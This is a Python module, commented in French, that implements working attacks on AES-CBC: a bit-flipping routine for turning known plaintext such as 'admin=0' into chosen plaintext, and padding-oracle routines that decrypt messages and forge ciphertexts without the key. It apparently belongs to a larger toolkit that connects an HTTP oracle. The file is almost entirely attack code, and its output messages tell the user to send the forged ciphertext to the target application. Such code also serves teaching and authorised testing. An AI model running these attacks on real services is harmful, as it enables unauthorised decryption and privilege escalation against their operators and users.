"""Attaques sur AES-CBC : bit-flipping et padding oracle, en Python pur.

- **Bit-flipping** : en CBC, modifier un octet du bloc de chiffré N altère, de
  façon contrôlée, le même octet du clair déchiffré du bloc N+1. Permet de
  transformer un clair connu en un clair choisi (ex: passer `admin=0` à
  `admin=1`) sans la clé.
- **Padding oracle** : si le serveur révèle (par un message, un code HTTP, un
  temps…) si le padding PKCS#7 d'un chiffré est valide, on déchiffre tout le
  message octet par octet — et on peut même forger un chiffré pour un clair
  choisi. Sans la clé.

Le cœur ne dépend d'aucun réseau : l'« oracle » est une fonction fournie
`oracle(ciphertext_bytes) -> bool`. Le routeur branche dessus un oracle HTTP.
"""
from __future__ import annotations

from typing import Callable


def _blocks(data: bytes, bs: int) -> list[bytes]:
    return [data[i:i + bs] for i in range(0, len(data), bs)]


# ── Bit-flipping CBC ───────────────────────────────────────────────────────
def bit_flip(ciphertext: bytes, offset: int, known: bytes, desired: bytes,
             block_size: int = 16, iv_included: bool = True) -> dict:
    """Modifie le chiffré pour que le clair à `offset` passe de `known` à
    `desired`. `offset` est la position (en octets) dans le CLAIR complet, IV
    non compté. On sacrifie le bloc de chiffré précédent (son clair devient
    illisible) : vise une zone où ça n'a pas d'importance.

    iv_included : True si `ciphertext` commence par l'IV (16 octets) ; on peut
    alors flipper le tout premier bloc via l'IV.
    """
    if len(known) != len(desired):
        return {"ok": False, "erreur": "known et desired doivent avoir la même longueur."}
    ct = bytearray(ciphertext)
    # Index, dans ct, de l'octet du chiffré précédent qui contrôle le clair
    # visé. Le clair du bloc k dépend du bloc de chiffré k-1 (ou de l'IV).
    # Avec IV inclus, le clair à l'offset o est contrôlé par l'octet o de ct
    # (le bloc précédent est décalé d'exactement un bloc = l'IV/bloc d'avant).
    base = offset if iv_included else offset - block_size
    if base < 0:
        return {"ok": False,
                "erreur": "Sans IV, impossible de flipper le tout premier bloc "
                          "(il n'a pas de bloc de chiffré précédent)."}
    for i in range(len(known)):
        j = base + i
        if j >= len(ct):
            return {"ok": False, "erreur": "offset hors du chiffré."}
        ct[j] ^= known[i] ^ desired[i]
    return {"ok": True, "nouveau_chiffre_hex": bytes(ct).hex(),
            "octets_modifies": list(range(base, base + len(known))),
            "verdict": ("Envoie nouveau_chiffre_hex. Le clair à l'offset visé devient "
                        "`desired`. Note : le bloc de chiffré juste avant est corrompu, "
                        "son clair sera du bruit.")}


# ── Padding oracle ─────────────────────────────────────────────────────────
def _recover_intermediate(prev: bytes, target: bytes, oracle: Callable[[bytes], bool],
                          block_size: int) -> bytearray:
    """Récupère I = D_k(target) (l'état intermédiaire) pour un bloc, via
    l'oracle de padding. Indépendant du bloc précédent réel."""
    inter = bytearray(block_size)
    for pad in range(1, block_size + 1):
        idx = block_size - pad
        forged = bytearray(block_size)
        # Les octets déjà connus : on les force à produire la valeur de padding.
        for k in range(idx + 1, block_size):
            forged[k] = inter[k] ^ pad
        found = False
        for guess in range(256):
            forged[idx] = guess
            if oracle(bytes(forged) + target):
                # Confirme (évite le faux positif quand pad=1 tombe sur un
                # padding plus long déjà présent) en touchant l'octet d'avant.
                if pad == 1 and idx > 0:
                    probe = bytearray(forged)
                    probe[idx - 1] ^= 0xFF
                    if not oracle(bytes(probe) + target):
                        continue
                inter[idx] = guess ^ pad
                found = True
                break
        if not found:
            raise ValueError(f"Oracle n'a validé aucun octet (pad={pad}). "
                             "Vérifie la détection « padding valide ».")
    return inter


def padding_oracle_decrypt(ciphertext: bytes, oracle: Callable[[bytes], bool],
                           block_size: int = 16, iv: bytes | None = None) -> dict:
    """Déchiffre un message AES-CBC via un oracle de padding.

    - ciphertext : soit IV||C1||C2..., soit C1||C2... si `iv` est fourni à part.
    - oracle(ct) : renvoie True si le padding PKCS#7 de `ct` est valide.
    """
    data = (iv + ciphertext) if iv is not None else ciphertext
    blocks = _blocks(data, block_size)
    if len(blocks) < 2:
        return {"ok": False, "erreur": "Il faut au moins un IV + un bloc de chiffré."}
    plaintext = bytearray()
    inters = []
    for n in range(1, len(blocks)):
        prev, target = blocks[n - 1], blocks[n]
        inter = _recover_intermediate(prev, target, oracle, block_size)
        inters.append(bytes(inter))
        plaintext += bytes(inter[i] ^ prev[i] for i in range(block_size))
    # Retire le padding PKCS#7 pour l'aperçu.
    unpadded = _strip_pkcs7(bytes(plaintext), block_size)
    return {
        "ok": True,
        "clair_hex": bytes(plaintext).hex(),
        "clair_sans_padding": _safe_text(unpadded),
        "clair_sans_padding_hex": unpadded.hex(),
        "blocs": len(blocks) - 1,
        "verdict": "Message déchiffré via l'oracle de padding, sans la clé.",
    }


def padding_oracle_encrypt(target_plaintext: bytes, oracle: Callable[[bytes], bool],
                           block_size: int = 16) -> dict:
    """Forge un chiffré (IV||C...) qui se déchiffre en `target_plaintext`, en
    utilisant seulement l'oracle de padding. On part du dernier bloc et on
    remonte : chaque bloc de chiffré est choisi pour donner l'intermédiaire
    voulu du bloc suivant."""
    pt = _pad_pkcs7(target_plaintext, block_size)
    pblocks = _blocks(pt, block_size)
    # Dernier bloc de chiffré : aléatoire fixé (ici des zéros) ; on remonte.
    cblocks = [bytes(block_size)]  # C_n (quelconque)
    for i in range(len(pblocks) - 1, -1, -1):
        c_next = cblocks[0]
        inter = _recover_intermediate(bytes(block_size), c_next, oracle, block_size)
        # On veut C_i tel que P_{i+1} = inter xor C_i  => C_i = inter xor P
        c_i = bytes(inter[j] ^ pblocks[i][j] for j in range(block_size))
        cblocks.insert(0, c_i)
    forged = b"".join(cblocks)
    return {"ok": True, "chiffre_forge_hex": forged.hex(),
            "blocs": len(cblocks),
            "verdict": ("Ce chiffré (IV = premier bloc) se déchiffre en ton clair. "
                        "Envoie-le à l'appli qui te laisse fournir le chiffré.")}


# ── Helpers PKCS#7 / texte ─────────────────────────────────────────────────
def _pad_pkcs7(data: bytes, bs: int) -> bytes:
    p = bs - (len(data) % bs)
    return data + bytes([p]) * p


def _strip_pkcs7(data: bytes, bs: int) -> bytes:
    if not data:
        return data
    p = data[-1]
    if 1 <= p <= bs and data[-p:] == bytes([p]) * p:
        return data[:-p]
    return data


def _safe_text(b: bytes) -> str:
    try:
        return b.decode("utf-8")
    except UnicodeDecodeError:
        return b.decode("latin1")
